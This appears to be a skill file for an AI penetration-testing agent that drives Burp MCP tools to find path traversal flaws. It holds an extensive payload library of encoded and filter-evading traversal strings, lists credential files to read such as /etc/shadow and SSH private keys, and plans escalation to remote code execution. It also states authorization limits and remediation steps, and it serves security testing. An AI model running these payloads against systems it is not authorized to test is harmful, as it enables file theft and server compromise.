---
skill: path-traversal
name: Path Traversal Testing (Orchestrator)
version: 1.0.0
category: file
severity: high
owasp: [A01:2021, A03:2021]
cwe: [CWE-22, CWE-23, CWE-35]
tags: [vapt, file, traversal, orchestrator]
mcp_tools: [send_http1_request, get_proxy_history, get_sitemap, set_active_editor_contents, url_encode]
inputs: [target, endpoints_with_path, test_user]
outputs: [findings.json, poc/, evidence/]
---

# Path Traversal (Orchestrator)

## Purpose
Entry point for path traversal — maps params that reference
filesystem paths and dispatches to specialists.

## Cross-references
- `80-directory-traversal` — `../` sequences to escape directory
- `81-local-file-inclusion` — include local files (code exec risk)
- `82-remote-file-inclusion` — include remote files (RCE)
- `83-arbitrary-file-read` — read any file (outcome)
- `84-arbitrary-file-write` — write any file (outcome)
- `85-insecure-file-download` — download endpoint traversal
- `86-zip-slip` — zip extraction traversal

## When to Use
- Any param that looks like a filename, path, or file ID.
- Download endpoints (`?file=`, `?path=`, `?filename=`).
- Include-style endpoints (`?page=`, `?template=`, `?view=`).
- API endpoints serving static content.
- Anywhere the app resolves files.

## Preconditions & Signals
- Param accepts path-like values.
- Response echoes filename or returns file content.
- Error messages mention filesystem (`/var/www/...`, `C:\...`).
- `404` vs `403` vs `500` differences.

## Agent Workflow

### Phase 0 — Inventory
1. Enumerate path-accepting endpoints via `get_proxy_history` +
   `get_sitemap`. Look for: `file`, `path`, `filename`, `dir`,
   `folder`, `page`, `template`, `view`, `include`, `download`,
   `resource`, `asset`, `load`, `read`, `doc`, `attachment`,
   `image`, `document`, `log`.
2. For each endpoint, capture a normal request → record response
   (content / errors).

### Phase 1 — Classification
3. Classify:
   - Download-style (returns file content) → `85`, `83`
   - Include-style (returns processed/rendered file) → `81`
   - Write-style (saves to path) → `84`
   - Both read + write → run both
   - Extract-style (zip / tar) → `86`

### Phase 2 — Traversal
4. `80-directory-traversal` — `../` to escape directory.
5. `83-arbitrary-file-read` — read `/etc/passwd` (Linux) or
   `C:\Windows\win.ini` (Windows).

### Phase 3 — Escalation
6. `81-local-file-inclusion` — include local files; if code execution
   possible, escalate to RCE.
7. `82-remote-file-inclusion` — include remote files; RCE.
8. `84-arbitrary-file-write` — write to attacker-chosen path.
9. `86-zip-slip` — if upload + extract.

### Phase 4 — Confirm
10. For read: prove you can read `/etc/passwd` (or Windows equivalent).
11. For write: write a marker file, verify it exists.
12. For include/RCE: execute command, capture output.

### Phase 5 — Consolidate
13. One finding per root cause (not per payload).
14. Write `findings.json`, `poc/`, `evidence/`.

## Payload Library (quick-reference)

**Linux traversal**
```
../../../../etc/passwd
../../../../../etc/passwd
../../../../../../etc/passwd
....//....//....//etc/passwd
..%2f..%2f..%2f..%2fetc/passwd
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd
..%252f..%252f..%252fetc/passwd
..%c0%af..%c0%afetc/passwd
..%ef%bc%8f..%ef%bc%8fetc/passwd
..%5c..%5c..%5cetc/passwd
```

**Windows traversal**
```
..\..\..\..\Windows\win.ini
..\..\..\..\Windows\System32\drivers\etc\hosts
..%5c..%5c..%5cWindows%5cwin.ini
..%255c..%255cWindows%255cwin.ini
....\\....\\Windows\\win.ini
..%2f..%2f..%2fWindows/win.ini
```

**Files to read (Linux)**
```
/etc/passwd
/etc/shadow
/etc/hosts
/etc/hostname
/etc/issue
/etc/group
/proc/self/environ
/proc/self/cmdline
/proc/self/cwd/app.py
/proc/self/fd/0
/var/log/apache2/access.log
/var/log/nginx/access.log
/var/log/auth.log
/home/<user>/.ssh/id_rsa
/root/.bash_history
```

**Files to read (Windows)**
```
C:\Windows\win.ini
C:\Windows\System32\drivers\etc\hosts
C:\Windows\win.ini
C:\boot.ini
C:\inetpub\wwwroot\web.config
C:\inetpub\logs\LogFiles\
```

**Path truncation**
```
../../../../etc/passwd\x00
../../../../etc/passwd%00
../../../../etc/passwd%00.php
../../../../etc/passwd...
```

**Encoding bypass**
```
%2e%2e%2f
%2e%2e%5c
..%2f
..%5c
..%252f
%252e%252e%252f
..%c0%af
..%ef%bc%8f
..%e0%80%af
%u002e%u002e%u002f
%uff0e%uff0e%u2215
....//
....\/
..\
../
```

**Filter evasion**
```
....//....//etc/passwd       (dots doubled)
....\/....\/etc/passwd       (slashes)
..\/..\/etc/passwd
..\/..\/..\/etc/passwd
..%2f..%2fetc/passwd
....%2f....%2fetc/passwd
..;/..;/etc/passwd           (Tomcat)
..;/..;/etc/passwd           (Spring)
```

**Absolute path attempt**
```
/etc/passwd
C:\Windows\win.ini
file:///etc/passwd
file:///c:/Windows/win.ini
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| `/etc/passwd` content returned | Traversal confirmed |
| `win.ini` content returned | Windows traversal confirmed |
| Error reveals filesystem path | Traversal potential |
| `403`/`404` but same content length | Possibly blocked; try bypass |
| `200` with file content | Confirmed |

## False Positives
- Param validated against allowlist (blocked).
- File content escaped.
- Path normalised before use.
- Response is app's 404 (SPA fallback).
- WAF blocks.

## Burp MCP Hooks
- `get_proxy_history` to capture path-like params.
- `send_http1_request` for each payload.
- `set_active_editor_contents` for Repeater.
- `url_encode` for encoding bypasses.
- Note: some payloads require raw encoding — use editor not URL-decoded
  mode.

## Reporting
Endpoint, param, technique, payload, file content proof, impact
(file read / RCE), CVSS.

## Remediation
- Allowlist filenames / paths.
- Reject `..`, `/`, `\` in user input.
- Resolve path against a base dir; verify result is inside base dir.
- Use file IDs not paths.
- Don't accept absolute paths.
- Canonicalise before validation.
- Run process as non-root.
- `open_basedir` (PHP), AppArmor / SELinux.

## Safety & Rules
- Authorized scope only.
- Use test account.
- Only read canary files (`/etc/passwd`, `win.ini`); don't dump
  full files.
- Do not read secrets (`/etc/shadow`, private keys) — stop at proof.
- Do not modify files.
- Do not use traversal to compromise server.
- Log every request.

## References
- OWASP: "Path Traversal"
- CWE-22 / CWE-23 / CWE-35
- PortSwigger: "Path traversal"
- OWASP WSTG: "Path Traversal"

## Card

```markdown
---
skill: path-traversal
card: true
full: full/79-path-traversal.md
severity: high
---
# Path Traversal — Card

## Purpose
Orchestrator for path traversal — reads and writes outside
intended directories.

## Load when
- Endpoint accepts path / filename / file params
- Download endpoint, include endpoint, file viewer

## Signals
- Param accepts `test.txt` → returns file content
- Error reveals filesystem path
- `..` in param returns 400/403 vs 200

## Top payloads
| Linux | Windows |
|---|---|
| `../../../../etc/passwd` | `..\..\..\Windows\win.ini` |
| `....//....//etc/passwd` | `..%5c..%5cWindows%5cwin.ini` |
| `..%2f..%2fetc/passwd` | `..%255c..%255cWindows%255cwin.ini` |
| `..%c0%af..%c0%afetc/passwd` | `....\\....\\Windows\\win.ini` |
| `%2e%2e%2f%2e%2e%2fetc/passwd` | `..%2f..%2fWindows/win.ini` |

## MCP tools
`get_proxy_history`, `send_http1_request`, `url_encode`,
`set_active_editor_contents`.

## Confirmed when
- `/etc/passwd` content returned → Linux traversal
- `win.ini` content returned → Windows traversal

## Load full skill for
- Include escalation (LFI → RCE)
- Encoding bypass catalogue
- Write-side traversal

## Cross-refs
- Directory traversal → `80` · LFI → `81` · RFI → `82`
- Arbitrary read → `83` · write → `84`
- Download → `85` · Zip slip → `86`
```